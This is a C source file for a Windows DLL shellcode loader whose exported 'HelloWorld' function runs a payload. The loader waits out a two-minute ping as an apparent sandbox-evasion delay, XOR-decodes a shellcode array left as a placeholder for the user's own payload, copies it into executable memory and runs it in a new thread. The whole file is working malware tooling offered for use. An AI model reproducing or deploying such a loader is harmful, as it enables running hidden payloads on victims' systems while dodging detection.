#include <stdio.h>
#include <windows.h>


void XorShellcode(IN PBYTE pShellcode, IN SIZE_T dwSize, IN BYTE bKey)
{
	for (SIZE_T i = 0; i < dwSize; i++)
	{
		pShellcode[i] = pShellcode[i] ^ bKey;
	}
}

void ShellcodeLoader()
{
	// Insert shellcode here
	unsigned char shellCode[] = "\x95\x21\xea\x8d\x99";

	//uncomment this to run a ping for 2min and delay execution
	STARTUPINFOA si = { 0 };
	PROCESS_INFORMATION pi = { 0 };
	HANDLE hProc = CreateProcessA(NULL, "C:\\Windows\\system32\\PING.exe localhost -n 120", NULL, NULL, FALSE, CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi);
	WaitForSingleObject(pi.hProcess, INFINITE);

	// uncomment this to xor your payload before execution
	XorShellcode(shellCode, sizeof(shellCode), 0x69);

	HANDLE hVirtualAlloc;
	SIZE_T  dwSize = sizeof(shellCode);

	// Allocate memory for the shellcode
	if ((hVirtualAlloc = VirtualAlloc(NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE)) == NULL) {
		return;
	}
	else {
	}

	// Copy shellcode into allocated memory
	if (memcpy(hVirtualAlloc, shellCode, dwSize) == NULL) {
		return;
	}
	else {
	}

	// Create a thread to execute the shellcode
	HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)hVirtualAlloc, NULL, 0, NULL);
	if (hThread == NULL) {
		return;
	}
	else {
	}

	MessageBoxA(NULL, "What is going on here? :)", NULL, NULL);

	// Wait for the thread to finish
	WaitForSingleObject(hThread, INFINITE);

}



__declspec(dllexport) void CALLBACK HelloWorld(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
	ShellcodeLoader();
}














BOOL APIENTRY DllMain( HMODULE hModule,
                       DWORD  ul_reason_for_call,
                       LPVOID lpReserved
                     )
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}

